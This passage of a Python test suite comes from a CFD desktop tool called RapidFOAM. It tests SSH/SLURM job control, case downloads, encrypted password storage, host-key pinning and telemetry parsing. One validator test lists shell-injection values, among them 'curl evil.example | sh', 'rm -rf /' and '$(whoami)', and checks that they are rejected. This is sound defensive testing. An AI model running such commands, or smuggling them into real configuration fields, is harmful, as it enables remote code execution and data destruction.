        """A running job is asked to write the current iteration and exit."""
        c = ClusterSSHClient()
        c.remote_repo_path = "/repo"
        calls = []

        def fake_run(cmd, timeout=60.0):
            calls.append(cmd)
            if "-o '%T|%j'" in cmd:
                return (0, "RUNNING|case_x", "")
            if cmd.startswith("[ -f "):
                return (0, "", "")
            if "sed -i" in cmd:
                return (0, "", "")
            if "squeue -h -j" in cmd:
                return (0, "", "")  # job has exited after the graceful stop
            return (0, "", "")

        with patch.object(c, "run_command", side_effect=fake_run):
            res = c.cancel_job("12345", timeout=1.0, poll=0.01)
        self.assertTrue(res["success"])
        self.assertEqual(res["mode"], "graceful")
        self.assertFalse(any(cmd.startswith("scancel") for cmd in calls))
        self.assertTrue(any("sed -i" in cmd and "writeNow" in cmd for cmd in calls))

    def test_cancel_job_falls_back_to_scancel(self):
        """A job that ignores writeNow is force-cancelled after the timeout."""
        c = ClusterSSHClient()
        c.remote_repo_path = "/repo"
        calls = []

        def fake_run(cmd, timeout=60.0):
            calls.append(cmd)
            if "-o '%T|%j'" in cmd:
                return (0, "RUNNING|case_y", "")
            if cmd.startswith("[ -f "):
                return (0, "", "")
            if "sed -i" in cmd:
                return (0, "", "")
            if "squeue -h -j" in cmd:
                return (0, "12345 still running", "")
            return (0, "", "")

        with patch.object(c, "run_command", side_effect=fake_run):
            res = c.cancel_job("12345", timeout=0.0, poll=0.01)
        self.assertEqual(res["mode"], "graceful-cancel")
        self.assertTrue(any(cmd.startswith("scancel") for cmd in calls))

    def test_download_directory_streams_remote_tar(self):
        """download_directory extracts a streamed remote tar (not per-file SFTP)."""
        import io
        import tarfile
        import tempfile

        def make_tar():
            buf = io.BytesIO()
            with tarfile.open(fileobj=buf, mode="w:gz") as t:  # the remote side runs gzip -1
                dinfo = tarfile.TarInfo("system")
                dinfo.type = tarfile.DIRTYPE
                t.addfile(dinfo)
                for name, data in (("log.simpleFoam", b"hello"), ("system/controlDict", b"abc")):
                    info = tarfile.TarInfo(name)
                    info.size = len(data)
                    if name == "log.simpleFoam":
                        info.mode = 0o755
                    t.addfile(info, io.BytesIO(data))
            return buf.getvalue()

        class FakeChannel:
            def recv_exit_status(self):
                return 0

            def settimeout(self, _timeout):
                return None

        class FakeStream(io.BytesIO):
            def __init__(self, data):
                super().__init__(data)
                self.channel = FakeChannel()

        class FakeClient:
            def __init__(self, payload):
                self.payload = payload
                self.commands = []

            def exec_command(self, command, timeout=None):
                self.commands.append(command)
                return io.BytesIO(), FakeStream(self.payload), io.BytesIO()

        client = FakeClient(make_tar())
        c = ClusterSSHClient()
        c._client = client
        snapshots = []
        with tempfile.TemporaryDirectory() as tmp:
            with patch.object(ClusterSSHClient, "is_connected", new_callable=PropertyMock, return_value=True), \
                    patch("rapidfoam.web.ssh_client.os.chmod") as chmod:
                stats = c.download_directory("/repo/cases/c1", tmp, lambda s: snapshots.append(dict(s)))
            # Regression: run.sh and Allrun lost their executable bit. Only such files are touched.
            touched = [(Path(call.args[0]).name, call.args[1] & 0o100) for call in chmod.call_args_list
                       if Path(call.args[0]).is_relative_to(Path(tmp).resolve().parent)
                       and Path(call.args[0]).name in ("log.simpleFoam", "controlDict")]
            self.assertEqual(touched, [("log.simpleFoam", 0o100)])
            self.assertTrue(any("tar -C" in cmd for cmd in client.commands))
            tar_cmds = [cmd for cmd in client.commands if " tar -C " in f" {cmd}"]
            self.assertEqual(len(tar_cmds), 1)
            # Level 1 via GZIP: the cluster's tar 1.26 rejects options in --use-compress-program.
            self.assertTrue(tar_cmds[0].startswith("env GZIP=-1 tar -C "), tar_cmds[0])
            self.assertIn(" -czf - .", tar_cmds[0])
            self.assertNotIn("--use-compress-program", tar_cmds[0])
            self.assertEqual(stats["files"], 2)
            self.assertEqual(stats["dirs"], 1)
            self.assertEqual(stats["bytes"], 8)
            self.assertEqual(snapshots[0]["files"], 0)
            self.assertEqual(snapshots[-1]["files"], 2)
            self.assertEqual((Path(tmp) / "log.simpleFoam").read_bytes(), b"hello")
            self.assertEqual((Path(tmp) / "system" / "controlDict").read_bytes(), b"abc")

    def test_download_directory_is_atomic_on_failure(self):
        """A mid-stream failure must not leave a partial case at the destination."""
        import io
        import tarfile
        import tempfile

        def make_partial_tar():
            buf = io.BytesIO()
            with tarfile.open(fileobj=buf, mode="w:gz") as t:
                data = b"partial"
                info = tarfile.TarInfo("system/controlDict")
                info.size = len(data)
                t.addfile(info, io.BytesIO(data))
            return buf.getvalue()

        class FakeChannel:
            def recv_exit_status(self):
                return 0

            def settimeout(self, _timeout):
                return None

        class FakeStream(io.BytesIO):
            def __init__(self, data):
                super().__init__(data)
                self.channel = FakeChannel()

        class FakeClient:
            def __init__(self, payload):
                self.payload = payload

            def exec_command(self, command, timeout=None):
                return io.BytesIO(), FakeStream(self.payload), io.BytesIO()

        # Truncate the tar so extraction fails partway through, simulating an
        # interrupted stream.
        payload = make_partial_tar()
        client = FakeClient(payload[: len(payload) // 2])
        c = ClusterSSHClient()
        c._client = client
        with tempfile.TemporaryDirectory() as parent:
            dest = Path(parent) / "case_atomic"
            with patch.object(ClusterSSHClient, "is_connected", new_callable=PropertyMock, return_value=True):
                with self.assertRaises((RuntimeError, tarfile.ReadError, EOFError, OSError)):
                    c.download_directory("/repo/cases/c1", dest)
            self.assertFalse(dest.exists())
            # No staging leftovers either.
            self.assertEqual(
                [p for p in Path(parent).iterdir() if p.name.startswith(".case_atomic.download-")],
                [],
            )

    def test_download_case_endpoint(self):
        """Starting a download returns immediately and progress is tracked."""
        from rapidfoam.web.routers.case import api_case_download

        with patch.object(ClusterSSHClient, "is_connected", new_callable=PropertyMock, return_value=True):
            with patch.object(ssh_client, "remote_file_exists", return_value=True):
                with patch.object(ssh_client, "download_directory",
                                  return_value={"files": 3, "dirs": 1, "bytes": 42, "total_bytes": 42}):
                    res = asyncio.run(api_case_download(CaseDownloadRequest(case_name="remote_case_zzz")))
                    prog = asyncio.run(api_case_download_progress("remote_case_zzz"))
        self.assertTrue(res["success"])
        self.assertTrue(res["started"])
        self.assertFalse(prog["active"])
        self.assertEqual(prog["files"], 3)
        self.assertEqual(prog["bytes"], 42)

    def test_download_case_requires_connection(self):
        """Downloading without an SSH session is rejected."""
        from rapidfoam.web.routers.case import api_case_download

        with patch.object(ClusterSSHClient, "is_connected", new_callable=PropertyMock, return_value=False):
            with self.assertRaises(HTTPException) as ctx:
                asyncio.run(api_case_download(CaseDownloadRequest(case_name="remote_case_zzz")))
            self.assertEqual(ctx.exception.status_code, 400)

    def test_download_case_rejects_existing_local(self):
        """Re-downloading a case that already exists locally is rejected (409)."""
        from rapidfoam.web.routers.case import api_case_download

        case_name = "already_local_probe"
        case_dir = Path("cases") / case_name
        case_dir.mkdir(parents=True, exist_ok=True)
        (case_dir / "marker").write_text("x")
        self.addCleanup(lambda: shutil.rmtree(case_dir, ignore_errors=True))

        with patch.object(ClusterSSHClient, "is_connected", new_callable=PropertyMock, return_value=True):
            with patch.object(ssh_client, "remote_file_exists", return_value=True):
                with self.assertRaises(HTTPException) as ctx:
                    asyncio.run(api_case_download(CaseDownloadRequest(case_name=case_name)))
        self.assertEqual(ctx.exception.status_code, 409)

    def test_download_case_overwrite_allows_redownload(self):
        """overwrite=true permits re-downloading an existing local case."""
        from rapidfoam.web.routers.case import api_case_download

        case_name = "already_local_overwrite_probe"
        case_dir = Path("cases") / case_name
        case_dir.mkdir(parents=True, exist_ok=True)
        (case_dir / "marker").write_text("x")
        self.addCleanup(lambda: shutil.rmtree(case_dir, ignore_errors=True))

        with patch.object(ClusterSSHClient, "is_connected", new_callable=PropertyMock, return_value=True):
            with patch.object(ssh_client, "remote_file_exists", return_value=True):
                with patch.object(ssh_client, "download_directory",
                                  return_value={"files": 0, "dirs": 0, "bytes": 0, "total_bytes": 0}):
                    res = asyncio.run(api_case_download(
                        CaseDownloadRequest(case_name=case_name, overwrite=True)
                    ))
        self.assertTrue(res["started"])

    def test_download_progress_endpoint(self):
        """The progress endpoint reports live stats and defaults to inactive."""
        from rapidfoam.web.state import _set_download_progress

        _set_download_progress("progress_probe", active=True, files=5, dirs=2, bytes=1000, total_bytes=2000)
        res = asyncio.run(api_case_download_progress("progress_probe"))
        self.assertTrue(res["active"])
        self.assertEqual(res["files"], 5)
        self.assertEqual(res["total_bytes"], 2000)

        res_unknown = asyncio.run(api_case_download_progress("no_such_progress_case"))
        self.assertFalse(res_unknown["active"])

    def test_download_active_endpoint(self):
        """The active endpoint lists in-progress downloads for UI restore."""
        from rapidfoam.web.state import _set_download_progress

        _set_download_progress("active_probe", active=True, files=1, bytes=2, total_bytes=4)
        res = asyncio.run(api_case_download_active())
        names = [d["case_name"] for d in res["downloads"]]
        self.assertIn("active_probe", names)

    def test_download_progress_registry_prunes_finished_entries(self):
        """Finished entries are kept for late pollers, then pruned on update."""
        from rapidfoam.web import state as web_state

        retention = web_state._DOWNLOAD_RETENTION_S
        with patch.object(web_state.time, "monotonic", return_value=1000.0):
            web_state._set_download_progress("stale_done", active=False, done=True)
        with patch.object(web_state.time, "monotonic", return_value=1000.0 + retention + 1):
            web_state._set_download_progress("fresh_done", active=False, done=True)
        self.addCleanup(web_state._download_progress.pop, "fresh_done", None)
        self.assertNotIn("stale_done", web_state._download_progress)
        self.assertIn("fresh_done", web_state._download_progress)
        # The internal bookkeeping timestamp never leaks into API snapshots.
        self.assertNotIn("_updated", web_state._get_download_progress("fresh_done"))

    def test_every_generated_log_is_viewable_in_the_studio(self):
        # Regression: log.surfaceCheck, topoSet, createPatch, decomposePar,
        # reconstructPar and layerSummary were written by the run scripts but
        # rejected by the log API and missing from the console dropdown.
        import re

        from rapidfoam.web.state import ALLOWED_LOG_TYPES

        src = Path(__file__).resolve().parents[1] / "src" / "rapidfoam"
        script_text = (src / "casegen" / "scripts.py").read_text(encoding="utf-8")
        emitted = set(re.findall(r"log\.([A-Za-z][A-Za-z.]*[A-Za-z])", script_text))
        self.assertTrue({"simpleFoam", "surfaceCheck", "topoSet"} <= emitted)
        self.assertEqual(emitted - ALLOWED_LOG_TYPES, set())

        html = (src / "web" / "static" / "index.html").read_text(encoding="utf-8")
        select = html[html.index('id="select-log-type"'):]
        select = select[:select.index("</select>")]
        options = set(re.findall(r'<option value="([^"]+)"', select))
        self.assertEqual(options, set(ALLOWED_LOG_TYPES))

        case_name = "test_surface_log_probe"
        case_dir = web_state.PROJECT_ROOT / "cases" / case_name
        self.addCleanup(shutil.rmtree, case_dir, True)
        case_dir.mkdir(parents=True, exist_ok=True)
        (case_dir / "log.surfaceCheck").write_text("Surface has no illegal triangles.\n", encoding="utf-8")
        res = asyncio.run(api_telemetry_logs(case_name, log_type="surfaceCheck"))
        self.assertEqual(res["log_file"], "log.surfaceCheck")
        self.assertIn("no illegal triangles", res["content"])

    def test_local_case_list_marks_divergence_guard_stop(self):
        # Regression: a divergence-guard stop ends simpleFoam with "End", so the
        # local case list showed the run as Completed.
        import shutil

        from rapidfoam.web.routers.cases import _invalidate_local_cases_cache, _scan_local_cases
        from rapidfoam.web.state import PROJECT_ROOT

        case_name = "test_diverged_status_probe"
        case_dir = PROJECT_ROOT / "cases" / case_name
        self.addCleanup(lambda: (shutil.rmtree(case_dir, ignore_errors=True), _invalidate_local_cases_cache()))
        forces = case_dir / "postProcessing" / "forces" / "0"
        forces.mkdir(parents=True, exist_ok=True)
        # Swinging forces: not converged, so the run reads as Completed until the guard is seen.
        rows = "".join(f"{i} (0.0 {-200.0 - 60.0 * (i % 2)} -50.0) (0 0 0) (0 0 0)\n" for i in range(1, 41))
        (forces / "force.dat").write_text("# Time total(fx fy fz)\n" + rows, encoding="utf-8")
        (case_dir / "log.simpleFoam").write_text("Time = 40\nEnd\n", encoding="utf-8")

        _invalidate_local_cases_cache()
        self.assertEqual(_scan_local_cases()[case_name]["status"], "Completed")

        (case_dir / "monitor_status.json").write_text(json.dumps({"status": "diverged", "iteration": 40}),
                                                     encoding="utf-8")
        _invalidate_local_cases_cache()
        listed = _scan_local_cases()[case_name]
        self.assertEqual(listed["status"], "Diverged")
        self.assertFalse(listed["converged"])

    def test_two_pass_meshing_local_status_stage_logs_and_slurm_merge(self):
        """Two-pass meshing must track log.snappyHexMesh.layering in status, stage, and log tail."""
        import shutil

        from rapidfoam.web.routers.cases import _invalidate_local_cases_cache, _scan_local_cases
        from rapidfoam.web.state import PROJECT_ROOT

        case_name = "test_two_pass_status_probe"
        case_dir = PROJECT_ROOT / "cases" / case_name
        self.addCleanup(lambda: (shutil.rmtree(case_dir, ignore_errors=True), _invalidate_local_cases_cache()))
        (case_dir / "system").mkdir(parents=True, exist_ok=True)
        (case_dir / "system" / "snappyHexMeshDict_layering").write_text("// pass 2\n", encoding="utf-8")
        (case_dir / "log.snappyHexMesh").write_text("Pass 1 snap\nEnd\n", encoding="utf-8")
        (case_dir / "log.snappyHexMesh.layering").write_text("Adding prism layers iter 1\n", encoding="utf-8")

        # 1. Local status must stay Meshing while Pass 2 is active (not Meshed from Pass 1 End)
        _invalidate_local_cases_cache()
        local_cases = _scan_local_cases()
        self.assertEqual(local_cases[case_name]["status"], "Meshing")

        # 2. Telemetry empty-state stage reports Pass 2 explicitly
        forces_res = asyncio.run(api_telemetry_forces(case_name))
        self.assertFalse(forces_res["has_data"])
        self.assertEqual(forces_res["stage"], "Meshing (Pass 2: Layers)")

        # 3. Log console API allows tailing snappyHexMesh.layering directly
        log_res = asyncio.run(api_telemetry_logs(case_name, log_type="snappyHexMesh.layering"))
        self.assertEqual(log_res["log_file"], "log.snappyHexMesh.layering")
        self.assertIn("Adding prism layers iter 1", log_res["content"])

        # 4. Pass 2 fatal error marks case Failed (not Meshed)
        (case_dir / "log.snappyHexMesh.layering").write_text("--> FOAM FATAL ERROR\n", encoding="utf-8")
        self.assertEqual(_scan_local_cases()[case_name]["status"], "Failed")

        # 5. Pass 2 completion transitions to Meshed
        (case_dir / "log.snappyHexMesh.layering").write_text("Layers done\nEnd\n", encoding="utf-8")
        self.assertEqual(_scan_local_cases()[case_name]["status"], "Meshed")
        forces_done = asyncio.run(api_telemetry_forces(case_name))
        self.assertEqual(forces_done["stage"], "Meshed")

        # 6. SLURM RUNNING job before log.simpleFoam starts stays Meshing (not prematurely Solving)
        remote_meshing = {
            "name": "cluster_two_pass_job",
            "status": "Meshed",
            "has_residuals": False,
            "has_forces": False,
            "has_mesh": False,
            "latest_iter": None,
            "modified": "2026-11-30 19:00:00",
            "modified_ts": 1900000000.0,
            "fidelity": "standard",
            "velocity": "20.0",
            "direction": "-z",
            "n_procs": 32,
            "stl_name": "wing.stl",
            "converged": False,
            "downforce": None,
            "drag": None,
            "ld_ratio": None,
        }
        slurm_queue = [{"job_id": "999001", "name": "cluster_two_pass_job", "state": "RUNNING"}]
        with patch.object(ClusterSSHClient, "is_connected", new_callable=PropertyMock, return_value=True):
            with patch.object(ClusterSSHClient, "get_slurm_queue", return_value=slurm_queue):
                with patch.object(ClusterSSHClient, "list_remote_cases_detailed", return_value=[remote_meshing]):
                    merged = {c["name"]: c for c in asyncio.run(api_list_cases())}
                    self.assertEqual(merged["cluster_two_pass_job"]["status"], "Meshing")


def _fake_dpapi(data, protect):
    """Reversible stand-in for DPAPI so the storage format is testable on any OS."""
    return (b"ENC:" + data) if protect else data[len(b"ENC:"):]


class TestSavedClusterPassword(unittest.TestCase):
    """The saved SSH password is DPAPI-encrypted at rest on Windows (password_dpapi)."""

    FAKE_PASSWORD = "not-a-real-pw-é!"

    def setUp(self):
        tmp = tempfile.TemporaryDirectory()
        self.addCleanup(tmp.cleanup)
        self.creds = Path(tmp.name) / "rapidfoam_cluster.json"
        file_patch = patch.object(web_state, "CREDENTIALS_FILE", self.creds)
        file_patch.start()
        self.addCleanup(file_patch.stop)

    def _save(self, **extra):
        cfg = {"host": "cluster.example", "port": 22, "username": "tester",
               "password": self.FAKE_PASSWORD, "save_password": True}
        cfg.update(extra)
        web_state.save_cluster_config(cfg)
        return json.loads(self.creds.read_text(encoding="utf-8"))

    def test_windows_format_has_no_plain_password(self):
        with patch.object(web_state, "_dpapi_available", return_value=True), \
                patch.object(web_state, "_dpapi", side_effect=_fake_dpapi):
            stored = self._save()
            self.assertNotIn("password", stored)
            self.assertEqual(base64.b64decode(stored["password_dpapi"]),
                             b"ENC:" + self.FAKE_PASSWORD.encode("utf-8"))
            self.assertNotIn(self.FAKE_PASSWORD, self.creds.read_text(encoding="utf-8"))
            loaded = web_state.get_saved_cluster_config()
        self.assertEqual(loaded["password"], self.FAKE_PASSWORD)
        self.assertNotIn("password_dpapi", loaded)
        self.assertEqual(loaded["host"], "cluster.example")

    def test_legacy_plain_password_is_read_and_migrated(self):
        self.creds.write_text(json.dumps({"host": "h", "username": "u", "save_password": True,
                                          "password": self.FAKE_PASSWORD}), encoding="utf-8")
        with patch.object(web_state, "_dpapi_available", return_value=True), \
                patch.object(web_state, "_dpapi", side_effect=_fake_dpapi):
            loaded = web_state.get_saved_cluster_config()
            self.assertEqual(loaded["password"], self.FAKE_PASSWORD)
            web_state.save_cluster_config(loaded)
        stored = json.loads(self.creds.read_text(encoding="utf-8"))
        self.assertNotIn("password", stored)
        self.assertIn("password_dpapi", stored)

    def test_non_windows_never_writes_plain_password(self):
        with patch.object(web_state, "_dpapi_available", return_value=False):
            stored = self._save()
            self.assertNotIn("password", stored)
            self.assertNotIn("password_dpapi", stored)
            self.assertNotIn(self.FAKE_PASSWORD, self.creds.read_text(encoding="utf-8"))
            self.assertEqual(stored["host"], "cluster.example")
            self.assertNotIn("password", web_state.get_saved_cluster_config())

    def test_tofu_host_key_pins_new_host_and_rejects_mismatch(self):
        from rapidfoam.web import ssh_client as sc

        if not sc.PARAMIKO_AVAILABLE:
            self.skipTest("paramiko not installed")
        import paramiko

        with tempfile.TemporaryDirectory() as tmp:
            kh = Path(tmp) / "known_hosts"
            key1 = paramiko.ECDSAKey.generate()
            key2 = paramiko.ECDSAKey.generate()

            # First connection pins the server's key into known_hosts.
            c1 = paramiko.SSHClient()
            sc._load_known_hosts(c1, kh)
            policy = sc._make_tofu_policy(kh)
            policy.missing_host_key(c1, "cluster.example", key1)
            self.assertTrue(kh.is_file())
            self.assertIn(f"cluster.example {key1.get_name()} {key1.get_base64()}", kh.read_text(encoding="utf-8"))

            # Subsequent connection loads the pinned key and detects a different key.
            c2 = paramiko.SSHClient()
            sc._load_known_hosts(c2, kh)
            self.assertTrue(c2.get_host_keys().check("cluster.example", key1))
            self.assertFalse(c2.get_host_keys().check("cluster.example", key2))

            # Friendly error explains the mismatch clearly.
            exc = paramiko.BadHostKeyException("cluster.example", key2, key1)
            msg = sc.friendly_ssh_error(exc, host="cluster.example")
            self.assertIn("host key mismatch", msg.lower())
            self.assertIn("ssh-keygen -R cluster.example", msg)

    def test_slurm_profile_validation_rejects_shell_injection(self):
        from fastapi import HTTPException

        from rapidfoam.config import validate_slurm_fields
        from rapidfoam.web.routers.cluster import api_cluster_save_profile_defaults

        # Legitimate club profile values pass cleanly.
        self.assertEqual(
            validate_slurm_fields({
                "qos": "cu_hpc",
                "partition": "cpu",
                "time": "04:00:00",
                "mem_per_cpu": "2G",
                "exclude": "cpu-dx360m4-[01-02]",
                "openfoam_module": ["GCC/11.3.0", "OpenMPI/4.1.4-GCC-11.3.0"],
                "openfoam_source": "/work/project/escience/Rapidamente/software/OpenFOAM-v2606/etc/bashrc",
            }),
            [],
        )
        # Poisoned openfoam_source / module / qos are rejected.
        for bad in (
            {"openfoam_source": "/etc/bashrc; curl evil.example | sh"},
            {"openfoam_source": "$(whoami)/bashrc"},
            {"openfoam_module": ["GCC/11.3.0 && rm -rf ~"]},
            {"qos": "cu_hpc\nrm -rf /"},
            {"qos": "\ncu_hpc"},
            {"partition": "cpu\n"},
            {"openfoam_module": ["\n/tmp/x.sh"]},
            {"openfoam_source": "\n/tmp/x.sh"},
            {"exclude": "node01;id"},
        ):
            self.assertTrue(validate_slurm_fields(bad), f"Expected rejection for {bad}")

        with self.assertRaises(HTTPException) as ctx:
            asyncio.run(api_cluster_save_profile_defaults({
                "host": "hpc.example",
                "slurm": {"openfoam_source": "/etc/bashrc; touch /tmp/pwn"},
            }))
        self.assertEqual(ctx.exception.status_code, 400)

    def test_unchecked_save_password_drops_both_forms(self):
        with patch.object(web_state, "_dpapi_available", return_value=True), \
                patch.object(web_state, "_dpapi", side_effect=_fake_dpapi):
            stored = self._save(save_password=False, password_dpapi="stale")
        self.assertNotIn("password", stored)
        self.assertNotIn("password_dpapi", stored)

    def test_encryption_failure_never_writes_plain_text(self):
        with patch.object(web_state, "_dpapi_available", return_value=True), \
                patch.object(web_state, "_dpapi", side_effect=OSError("boom")), \
                self.assertLogs("rapidfoam.web", level="WARNING"):
            stored = self._save()
        self.assertNotIn("password", stored)
        self.assertNotIn("password_dpapi", stored)
        self.assertEqual(stored["host"], "cluster.example")

    def test_undecryptable_token_means_no_saved_password(self):
        self.creds.write_text(json.dumps({"host": "h", "password_dpapi": "AAAA"}), encoding="utf-8")
        with patch.object(web_state, "_dpapi_available", return_value=True), \
                patch.object(web_state, "_dpapi", side_effect=OSError("other user")), \
                self.assertLogs("rapidfoam.web", level="WARNING"):
            self.assertNotIn("password", web_state.get_saved_cluster_config())
            res = asyncio.run(api_get_saved_config())
        self.assertFalse(res["has_saved_password"])

    def test_saved_config_endpoint_exposes_only_a_flag(self):
        with patch.object(web_state, "_dpapi_available", return_value=True), \
                patch.object(web_state, "_dpapi", side_effect=_fake_dpapi):
            self._save()
            res = asyncio.run(api_get_saved_config())
        self.assertTrue(res["has_saved_password"])
        self.assertNotIn("password", res)
        self.assertNotIn("password_dpapi", res)
        self.assertNotIn(self.FAKE_PASSWORD, json.dumps(res))

    @unittest.skipUnless(os.name == "nt", "DPAPI is Windows-only")
    def test_real_dpapi_round_trip(self):
        stored = self._save()
        self.assertNotIn("password", stored)
        token = base64.b64decode(stored["password_dpapi"])
        self.assertNotIn(self.FAKE_PASSWORD.encode("utf-8"), token)
        self.assertEqual(web_state.get_saved_cluster_config()["password"], self.FAKE_PASSWORD)


class TelemetryEnrichmentTests(unittest.TestCase):
    """Tests for run-summary strip, enriched per-part breakdown, and Pass 2 illegal-face parsing."""

    def test_parse_stage_timing_and_recipe(self):
        from rapidfoam.web.services.telemetry import parse_stage_timing, summarize_run_recipe

        timing = parse_stage_timing(
            "job_start 1000\nmesh_start 1020\nmesh_end 1680\nsolver_start 1700\nsolver_end 5300\n",
            n_procs=16,
        )
        self.assertTrue(timing["available"])
        self.assertEqual(timing["mesh_seconds"], 660.0)
        self.assertEqual(timing["solver_seconds"], 3600.0)
        self.assertEqual(timing["total_seconds"], 4300.0)
        self.assertAlmostEqual(timing["core_hours"], round(4300.0 * 16 / 3600.0, 2), places=2)

        recipe = summarize_run_recipe(
            {
                "fidelity": "standard",
                "parallel": {"n_procs": 16},
                "turbulence": {"model": "kOmegaSST"},
                "flow": {"ground_mode": "moving"},
                # The keys the case builder writes: the measured blockage, not its target.
                "domain": {"blockage": 0.01},
                "domain_blockage": {"target": 0.01, "blockage": 0.005},
                "mesh_params": {"base_cell_size": 0.102, "grading_info": {"mode": "core", "ratio": 8.0}},
                "layers": {"y_plus_target": 40, "two_pass": True},
                "schemes": {"div_U": "bounded Gauss limitedLinearV 1"},
            },
            timing,
        )
        self.assertTrue(recipe["available"])
        self.assertEqual(recipe["fidelity"], "standard")
        self.assertEqual(recipe["grading"], "core R=8")
        self.assertEqual(recipe["blockage_pct"], 0.5)
        self.assertEqual(recipe["base_cell_m"], 0.102)
        self.assertEqual(recipe["div_u"], "limitedLinearV 1")
        self.assertEqual(recipe["timing"]["mesh_seconds"], 660.0)

    def test_per_part_forces_includes_shares_and_pressure_viscous_split(self):
        from rapidfoam.web.services.telemetry import _per_part_forces

        seg = (
            "# Time total_x total_y total_z pressure_x pressure_y pressure_z viscous_x viscous_y viscous_z\n"
            "100 0.0 -60.0 -5.0 0.0 -58.0 -4.0 0.0 -2.0 -1.0\n"
            "101 0.0 -60.0 -5.0 0.0 -58.0 -4.0 0.0 -2.0 -1.0\n"
        )
        parts = _per_part_forces(
            {"front_wing": [seg]},
            drag_idx=2,
            drag_sign=-1,
            df_idx=1,
            df_sign=-1,
            sym_scale=2.0,
            total_drag=40.0,
            total_downforce=200.0,
        )
        fw = parts["front_wing"]
        self.assertAlmostEqual(fw["drag"], 10.0)
        self.assertAlmostEqual(fw["drag_pressure"], 8.0)
        self.assertAlmostEqual(fw["drag_viscous"], 2.0)
        self.assertAlmostEqual(fw["drag_share_pct"], 25.0)
        self.assertAlmostEqual(fw["downforce"], 120.0)
        self.assertAlmostEqual(fw["downforce_share_pct"], 60.0)

    def test_parse_layering_diagnostics_tracks_last_pass_illegal_faces(self):
        from rapidfoam.postproc.checkmesh import parse_layering_diagnostics

        text = (
            "Detected 12 illegal faces (concave, zero area or negative cell pyramid volume)\n"
            "Finished meshing in = 307.4 s.\n"
            "Finished meshing with 3 illegal faces (concave, zero area or negative cell pyramid volume)\n"
            "Finished meshing in = 660.2 s.\n"
        )
        diag = parse_layering_diagnostics(text)
        self.assertTrue(diag["available"])
        self.assertEqual(diag["illegal_faces"], 3)
        self.assertTrue(diag["has_illegal"])
        self.assertAlmostEqual(diag["snappy_time_s"], 660.2)

        clean = parse_layering_diagnostics("Detected 0 illegal faces\nFinished meshing in = 250.0 s.\n")
        self.assertEqual(clean["illegal_faces"], 0)
        self.assertFalse(clean["has_illegal"])


class DesktopAndUpdaterTests(unittest.TestCase):
    """Tests for frozen workspace paths, app info, desktop helpers, and update checks."""

    def test_semver_comparison(self):
        from rapidfoam.web.services.updater import is_newer_version, parse_semver

        self.assertEqual(parse_semver("v1.10.2"), (1, 10, 2))
        self.assertEqual(parse_semver("2.0"), (2, 0, 0))
        self.assertIsNone(parse_semver("not-a-version"))
        self.assertTrue(is_newer_version("v1.10.0", "1.9.0"))
        self.assertTrue(is_newer_version("2.0.0", "1.9.9"))
        self.assertFalse(is_newer_version("1.9.0", "1.9.0"))
        self.assertFalse(is_newer_version("1.8.9", "1.9.0"))

    def test_ensure_workspace_creates_dirs_and_seeds_once(self):
        import tempfile

        from rapidfoam.web.state import ensure_workspace

        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            seed = root / "bundle"
            (seed / "defaults" / "configs").mkdir(parents=True)
            (seed / "defaults" / "configs" / "config.json").write_text('{"seeded": true}\n', encoding="utf-8")

            ws = root / "user_data"
            ensure_workspace(ws, seed_root=seed)
            for sub in ("configs", "stl", "cases"):
                self.assertTrue((ws / sub).is_dir())
            self.assertEqual(json.loads((ws / "configs" / "config.json").read_text(encoding="utf-8")), {"seeded": True})

            # Must never overwrite an existing user config.json on subsequent launches.
            (ws / "configs" / "config.json").write_text('{"user": 1}\n', encoding="utf-8")
            ensure_workspace(ws, seed_root=seed)
            self.assertEqual(json.loads((ws / "configs" / "config.json").read_text(encoding="utf-8")), {"user": 1})

    def test_default_data_dir_respects_env_and_frozen_mode(self):
        import tempfile

        from rapidfoam.web import state as ws

        with tempfile.TemporaryDirectory() as tmp:
            with patch.dict(os.environ, {"RAPIDFOAM_DATA_DIR": tmp}, clear=False):
                self.assertEqual(ws.default_data_dir(), Path(tmp).resolve())
        with patch.dict(os.environ, {"RAPIDFOAM_DATA_DIR": ""}, clear=False), \
                patch.object(ws, "is_frozen", return_value=True):
            frozen_dir = ws.default_data_dir()
            self.assertEqual(frozen_dir.name, "RapidFOAM")

    def test_cached_update_check_returns_instead_of_hanging(self):
        """The cache hit decorated the result while holding the lock _decorate_status needs."""
        import threading
        import time

        from rapidfoam.web.services import updater

        with patch.object(updater, "_lock", threading.Lock()), \
                patch.object(updater, "_cached_result", {"checked": True, "available": False}), \
                patch.object(updater, "_cached_at", time.monotonic()):
            results: list = []
            worker = threading.Thread(target=lambda: results.append(updater.check_for_updates()), daemon=True)
            worker.start()
            worker.join(5)
            self.assertFalse(worker.is_alive(), "check_for_updates() hung on a cached result")
        self.assertEqual(results[0]["state"], "up_to_date")

    def test_app_info_and_update_check_endpoints(self):
        import io
        import urllib.error

        from rapidfoam.web.routers.app_meta import (
            api_app_info,
            api_app_update_check,
            api_app_update_install,
        )
        from rapidfoam.web.services import updater

        updater.clear_update_cache()
        self.addCleanup(updater.clear_update_cache)

        info = asyncio.run(api_app_info())
        self.assertIn("version", info)
        self.assertIn("data_dir", info)
        self.assertFalse(info["can_auto_update"])

        class _Resp:
            def __init__(self, body: bytes):
                self._buf = io.BytesIO(body)

            def read(self) -> bytes:
                return self._buf.read()

            def __enter__(self):
                return self

            def __exit__(self, *args):
                return False

        payload = json.dumps({
            "tag_name": "v99.0.0",
            "html_url": "https://github.com/tadtapongc/RapidFOAM/releases/tag/v99.0.0",
            "body": "Release notes",
        }).encode("utf-8")
        with patch("urllib.request.urlopen", return_value=_Resp(payload)):
            res = asyncio.run(api_app_update_check(force=True))
        self.assertTrue(res["checked"])
        self.assertTrue(res["available"])
        self.assertEqual(res["latest_version"], "99.0.0")
        self.assertFalse(res["can_auto_install"])

        # 404 (no published release yet) is treated cleanly as up-to-date, not an error.
        err404 = urllib.error.HTTPError("https://api.github.com/...", 404, "Not Found", {}, None)
        with patch("urllib.request.urlopen", side_effect=err404):
            res404 = asyncio.run(api_app_update_check(force=True))
        self.assertTrue(res404["checked"])
        self.assertFalse(res404["available"])
        self.assertIsNone(res404["error"])

        # Auto-install refuses cleanly outside a Velopack-managed frozen build.
        with self.assertRaises(HTTPException) as ctx:
            asyncio.run(api_app_update_install())
        self.assertEqual(ctx.exception.status_code, 400)

    def test_velopack_background_download_and_instant_restart(self):
        import threading
        import time as _time
        from types import SimpleNamespace

        from rapidfoam.web.routers.app_meta import (
            api_app_update_check,
            api_app_update_install,
            api_app_update_status,
        )
